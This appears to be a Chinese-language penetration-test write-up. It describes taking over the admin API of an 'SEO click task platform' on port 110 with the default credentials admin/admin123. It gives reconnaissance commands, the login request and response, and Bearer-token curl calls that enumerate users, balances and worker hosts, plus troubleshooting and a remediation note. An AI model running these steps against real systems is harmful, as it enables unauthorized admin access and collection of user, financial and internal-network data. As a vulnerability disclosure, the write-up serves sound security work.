# 「SEO 点击任务平台」默认口令 admin/admin123 → 管理员 Bearer token

## 前置条件
- 目标主机存在 **非标端口** 110/TCP 开放（本例由 naabu 全端口扫描发现，常规 80/443 漏扫不会覆盖）。
- `nmap -sV -p110 <HOST>` 返回 `Microsoft-IIS/10.0`；应用为 ASP.NET Core（程序集/标题 `SeoTool.Web`，页面标题「SEO 点击任务平台」）。
- 管理员账号沿用默认口令 `admin / admin123`，且 `mustChangePassword=false`（未强制首登改密）。

## 指纹
```bash
nmap -sV -p110 <HOST>
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{content_type}\n' http://<HOST>:110/
```

## 步骤 1 默认口令登录
```http
POST /api/auth/login HTTP/1.1
Host: <HOST>:110
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"admin123"}
```
命中回显：
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"token":"<REDACTED>","mustChangePassword":false,
 "user":{"id":100000,"username":"admin","role":0}}
```
判据：`role=0` 即管理员；`mustChangePassword=false` 说明后台没有强制改密，凭据可长期复用。

阴性对照（必须做，排除误报）：
```bash
# 同一接口、同一账号、只换口令
admin/123456   -> 401 {"message":"用户名或密码错误（还剩 4 次机会）"}
admin/admin888 -> 401 同上
admin/12345678 -> 401 同上
```
注意「还剩 N 次机会」会递减 —— 存在失败计数，命中即停，不要继续跑字典。

## 步骤 2 验证权限（Bearer token）
```bash
TOKEN='<REDACTED>'
curl -s --noproxy '*' -H "Authorization: Bearer $TOKEN" http://<HOST>:110/api/me
curl -s --noproxy '*' -H "Authorization: Bearer $TOKEN" http://<HOST>:110/api/admin/users
curl -s --noproxy '*' -H "Authorization: Bearer $TOKEN" http://<HOST>:110/api/admin/workers
```
回显要点：
- `/api/me` → `{"id":100000,"username":"admin","role":0,"balance":10000,"frozen":231,"available":9769}`
- `/api/admin/users` → 全部后台用户（id/username/role/enabled/balance/createdAt/locked）
- `/api/admin/workers` → 挂载的工作节点，例如
  ```json
  [{"id":1,"nodeKey":"10_1_0_13-0cd939ca","name":"10_1_0_13-后端",
    "machine":"OS=Microsoft Windows NT 10.0.20348.0 CPU=4",
    "maxParallel":3,"online":true,"status":1}]
  ```
  `machine` 直接泄露宿主 OS 构建号（20348 = Windows Server 2022），`nodeKey` 前缀为内网 IP 下划线形式，可用于推断内网网段。
- `/api/admin/tasks`、余额/流水接口同为只读面，按需枚举。

## 影响
仅凭默认口令取得管理员 API 全量只读能力：后台用户清单、点击任务、余额与冻结/可用资金、工作节点及宿主机指纹。攻击面属于"运营数据 + 内网拓扑"，不做写操作即可完成收集。

## 失败排查
| 现象 | 原因 |
|---|---|
| 连接超时/空回显 | 本机代理劫持 → 加 `--noproxy '*'` |
| 415 / 400 | 缺 `Content-Type: application/json` 或 body 非 JSON |
| 404 | 端口/路径错；80、443 上可能是完全另一套应用，必须显式 `:110` |
| 401「还剩 N 次机会」 | 口令错，且已消耗失败计数，N 归零前停手 |
| 200 但 /api/admin/* 401 | token 是普通用户，`role` 不为 0 |

## 处置建议
改默认口令 + 开启首登强改密 + 该管理端口不对公网开放（迁内网或加 ACL）。